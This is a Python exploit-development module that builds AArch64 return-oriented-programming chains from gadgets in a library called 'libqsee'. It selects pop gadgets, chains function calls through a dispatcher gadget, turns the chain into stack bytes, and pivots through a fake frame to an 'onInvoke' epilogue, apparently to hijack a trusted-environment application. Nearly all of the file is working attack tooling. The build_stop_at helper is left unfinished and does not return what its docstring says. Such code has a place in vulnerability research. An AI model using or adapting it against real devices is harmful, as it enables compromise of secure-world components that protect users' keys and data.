import struct
from rop_compose import extract_pop_gadgets, LQ_WORDS

LQ_POPS = extract_pop_gadgets(LQ_WORDS, 'lq')

CLEAN_POPS = []
for p in LQ_POPS:
    if p['sp_delta'] > 0x100:
        continue
    rl = {r: off for r, off in p['reg_loads'].items() if r != 30}
    vals = list(rl.values())
    if len(vals) != len(set(vals)) or p['x30_off'] in vals:
        continue
    parts = p['seq'].split(' ; ')[:-1]
    if not all(pt.startswith('ldr ') or pt.startswith('ldp ') or pt.startswith('add sp, sp,') for pt in parts):
        continue
    p2 = dict(p)
    p2['reg_loads'] = rl
    CLEAN_POPS.append(p2)

# Pure ldp x29, x30, [sp], #0x20; ret gadget at libqsee offset 0x30
LD_X29_X30_G = None
for p in CLEAN_POPS:
    if p['start'] == 0x30 and p['reg_loads'].get(29) == 0:
        LD_X29_X30_G = p
        break
if LD_X29_X30_G is None:
    LD_X29_X30_G = {'start': 0x30, 'sp_delta': 0x20, 'x30_off': 8, 'reg_loads': {29: 0}, 'seq': 'ldp x29, x30, [sp], #0x20 ; ret'}


class LqRopBuilder:
    """Builds linear libqsee ROP on a fresh stack at chain_sp (where 0x57174 epilogue starts with sp=chain_sp).
    Entry expectation: 0x57174 runs with sp = chain_sp -> x29=[chain_sp], x30=[chain_sp+8], sp becomes chain_sp+0x30 and jumps to [chain_sp+8].
    """
    def __init__(self, lq_base):
        self.lq_base = lq_base
        self.items = []

    def _add_pop_item(self, p, slots_override=None):
        slots = {}
        for r, off in p['reg_loads'].items():
            slots[off] = 0
        if slots_override:
            for off, v in slots_override.items():
                slots[off] = v
        it = {'kind': 'pop', 'pc_va': self.lq_base + p['start'], 'sp_delta': p['sp_delta'], 'x30_off': p['x30_off'], 'slots': slots}
        self.items.append(it)
        return it

    def set_regs_tracked(self, reg_map, cur_state):
        pending = dict(reg_map)
        while pending:
            best = None; best_score = None
            for p in CLEAN_POPS:
                sets_now = [r for r in p['reg_loads'] if r in pending]
                if not sets_now:
                    continue
                side_clobber = sum(1 for r in p['reg_loads'] if r not in pending and cur_state.get(r) is not None)
                score = (-len(sets_now), side_clobber, p['sp_delta'])
                if best_score is None or score < best_score:
                    best_score = score; best = p
            if best is None:
                raise RuntimeError(f'cannot pop regs {list(pending)}')
            slots = {}
            for r, off in best['reg_loads'].items():
                if r in pending:
                    slots[off] = pending[r]
                else:
                    slots[off] = cur_state.get(r) if cur_state.get(r) is not None else 0
            self.items.append({'kind': 'pop', 'pc_va': self.lq_base + best['start'], 'sp_delta': best['sp_delta'], 'x30_off': best['x30_off'], 'slots': slots})
            for r, off in best['reg_loads'].items():
                cur_state[r] = slots[off]
            for r in list(pending.keys()):
                if r in best['reg_loads']:
                    del pending[r]

    def call(self, fn_va, a0, a1, a2, cur_state):
        # 0x6bfb8: mov x3,x0; mov x0,x21; mov x1,x20; mov x2,x19; ldp x20,x19,[sp,#0x20]; ldr x21,[sp,#0x10]; ldp x29,x30,[sp],#0x30; br x3
        self.set_regs_tracked({0: fn_va, 21: a0, 20: a1, 19: a2}, cur_state)
        slots = {0: 0, 0x10: 0, 0x20: 0, 0x28: 0}
        self.items.append({'kind': 'call', 'pc_va': self.lq_base + 0x6bfb8, 'sp_delta': 0x30, 'x30_off': 8, 'slots': slots})
        cur_state[20] = 0; cur_state[19] = 0; cur_state[21] = 0; cur_state[29] = 0
        cur_state[0] = None

    def append_raw_item(self, pc_va, sp_delta, x30_off, slots):
        self.items.append({'kind': 'raw', 'pc_va': pc_va, 'sp_delta': sp_delta, 'x30_off': x30_off, 'slots': dict(slots)})

    def build_stop_at(self, stop_pc):
        """Chain's last item x30 slot = stop_pc; returns (first_item_pc, mem_dict, end_sp)."""
        mem = {}
        def w64(a, v):
            for k in range(8):
                mem[a + k] = (v >> (8 * k)) & 0xff
        return mem, w64

    def materialize(self, chain_sp, final_item_x30_value):
        mem = {}
        def w64(a, v):
            for k in range(8):
                mem[a + k] = (int(v) >> (8 * k)) & 0xff
        cur_sp = chain_sp + 0x30
        for it in self.items:
            it['sp_entry'] = cur_sp
            cur_sp += it['sp_delta']
        w64(chain_sp, 0)
        w64(chain_sp + 8, self.items[0]['pc_va'] if self.items else final_item_x30_value)
        for i, it in enumerate(self.items):
            sp_e = it['sp_entry']
            for off, val in it['slots'].items():
                w64(sp_e + off, val)
            nx = self.items[i + 1]['pc_va'] if i + 1 < len(self.items) else final_item_x30_value
            w64(sp_e + it['x30_off'], nx)
        min_a = min(mem)
        max_a = max(mem)
        buf = bytearray(max_a - min_a + 8)
        for a, b in mem.items():
            buf[a - min_a] = b
        return min_a, bytes(buf)


def append_exit_to_oninvoke_epilogue(rop, km_base, s_after, exit_frame_src_va, cur_state):
    """Appends ROP calls to write 0x60 fake frame to F_exit = s_after - 0x60 and pivots via libqsee 0x40e48 to onInvoke epilogue km_base+0x2f5c.
    The caller must have already placed 0x60 fake frame bytes at exit_frame_src_va with:
      [+0x08] = km_base + 0x2f5c  (0x40e48 x30 -> ret target)
      [+0x50] = 0                 (x20 -> w20 -> w0 = 0 in onInvoke epilogue 0x2f5c)
    """
    F_exit = s_after - 0x60
    # memcpy(F_exit, exit_frame_src_va, 0x60)
    rop.call(rop.lq_base + 0x6c824, F_exit, exit_frame_src_va, 0x60, cur_state)
    # set x29 = F_exit and jump to libqsee+0x40e48: use last raw item ldp x29, x30,[sp],#0x20;ret with x30 = lq+0x40e48
    # set_regs_tracked sets x29 first, then raw item loads x29 from slot 0 again (set same F_exit) and x30 from slot 8 (materialize overwrites x30 slot with final_item_x30_value -> pass lq+0x40e48 as final_item_x30_value!)
    rop.set_regs_tracked({29: F_exit}, cur_state)
    # Final materialize must use final_item_x30_value = rop.lq_base + 0x40e48!
    return F_exit
